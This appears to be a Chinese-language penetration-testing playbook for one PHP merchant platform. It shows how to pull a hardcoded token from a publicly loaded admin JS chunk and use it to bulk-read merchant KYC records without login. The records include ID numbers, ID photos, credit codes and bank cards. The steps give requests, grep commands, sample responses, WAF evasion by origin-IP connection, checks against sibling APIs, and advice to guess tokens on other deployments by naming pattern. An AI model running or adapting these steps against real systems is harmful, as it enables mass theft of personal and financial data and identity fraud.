# 商户资料 /merchant_list_api.php —— 前端硬编码 token → 零登录批量导出商户 KYC

## 适用面
自研 PHP 商户入驻/资料接口：后端 `merchant_list_api.php` 以 query 参数 `token` 作为唯一鉴权，
token 以常量写死在**无需登录即可访问**的管理端 SPA 的一个 chunk 里，且该 chunk 直接包含
`fetch("/merchant_list_api.php?token="+encodeURIComponent(this.token))`。
同站点常并行存在 `/merchant_monitor/api.php`、`/mer_contract/api.php`、`/zhc_paybox/api.php`、
`/equity_pool/api.php` 等同模式模块（各用各的 key/token）。本接口的泄露面最大：
不是经营数据，而是完整实名 KYC。

## 前置条件
- 无需账号 / Cookie / X-Token
- 目标 Web 端口可达；本机有代理时 curl 加 `--noproxy '*'`（或 `--resolve` 直连源站 IP，避免代理改写回包导致假阴性）
- 可选：playwright chromium 加载 `/system` 管理页并抓包

## 步骤 1：从公开管理端 chunk 取 token 与接口绑定关系
chunk 文件名带 hash（本例 `chunk-4263b897.js`），**不要写死**，按内容找：

```
GET /system/ HTTP/1.1
Host: <target>
```
从 `/system` 页面引用的 chunk 列表中逐个下载并检索：
```
grep -n 'merchant_list_api\|token:' <chunk>.js
```
命中形如：
```js
token:"<REDACTED>",            // 命名形如 <产品前缀>_<模块>_<年份>
...
fetch("/merchant_list_api.php?token="+encodeURIComponent(this.token))
```
该 chunk 由无需登录的 `/system` 页面加载，因此 token 对任何访客可见。

## 步骤 2：零凭据批量读取 KYC
```
GET /merchant_list_api.php?token=<TOKEN> HTTP/1.1
Host: <target>
Accept: application/json
```
实测响应 `HTTP 200` / 12475 字节 / `application/json`：
```json
{"code":0,"data":[
  {"id":"..","user_id":"..",
   "mer_name":"..","real_name":"..","mer_phone":"1**********","mer_address":"..",
   "id_card_no":"******************",
   "id_card_front":"https://<target>/uploads/merchant_self/....jpeg",
   "id_card_back":"https://<target>/uploads/merchant_self/....jpeg",
   "license_name":"..","uscc":"..",
   "bank_cards":[{...}]},
  ...
]}
```
实测共 14 条（data 长度即泄露商户数）。字段清单（原文照抄）：
`id`, `user_id`, `mer_name`, `real_name`, `mer_phone`, `mer_address`,
`id_card_no`, `id_card_front`, `id_card_back`, `license_name`, `uscc`, `bank_cards[]`
（银行卡含卡号 / 户名 / 开户行）。

## 步骤 3：负控（确认 token 是唯一闸门）
| 请求 | 响应 | 含义 |
|---|---|---|
| `GET /merchant_list_api.php`（无 token） | `403 {"code":403,"msg":"forbidden"}` | 接口存在且默认拒绝匿名 |
| `GET /merchant_list_api.php?token=<正确>` | `200 {"code":0,"data":[...]}` | 成立，整库返回 |
| `GET /merchant_list_api.php?token=<错误>` | 应为 `403 forbidden` | 若返回数据说明 token 校验被绕过（更强） |

与同站其它模块对照可排除「网关兜底回显」：`/score/api.php` 无参返回
`{"code":401,"message":"请先登录"}`，说明该应用能区分 401/403/404。

## 步骤 4：真实性对账（证明是生产台账而非测试数据）
把本接口返回的 `mer_id` 与该站 `/merchant_monitor/api.php?key=<K>&action=merchants`
的 `mer_id` 集合比对：实测 38 / 39 / 47 等完全一致，且 `mer_name` 同一。
证件照 URL 只做 `HEAD` 取状态码，不落原文。

## 判据速记
| 现象 | 含义 |
|---|---|
| 200 + `{"code":0,"data":[...]}` | 成立，data 长度 = 泄露商户数 |
| 403 `forbidden` | token 缺失/错误 → 回步骤 1 重取 |
| 200 但 data 为空 | 库空，或接口还有分页/筛选参数（看 chunk 里 fetch 拼接） |
| 404 | 接口路径或 chunk 已改版 |
| 返回 HTML/挑战页 | WAF 拦截页，改直连源站 IP + `--resolve` |

## 处置注意
- 泄露内容含 18 位身份证号、证件照原图、统一社会信用代码与银行账户，
  属最高敏感个人信息（可冒名注册商户 / 开通支付通道 / 洗钱），
  取证只保留响应码、长度和 1 条脱敏样例，不做全量导出。
- token 为产品级静态串，同套系统部署的其他站点可能同值或同命名规律；
  横向时优先按「产品前缀_模块_年份」的命名猜测，但仍以从目标自身 JS 现取为准。
- 同一根因下的兄弟接口见 `/mer_contract/api.php`、`/merchant_monitor/api.php`、
  `/zhc_paybox/api.php`、`/equity_pool/api.php`。
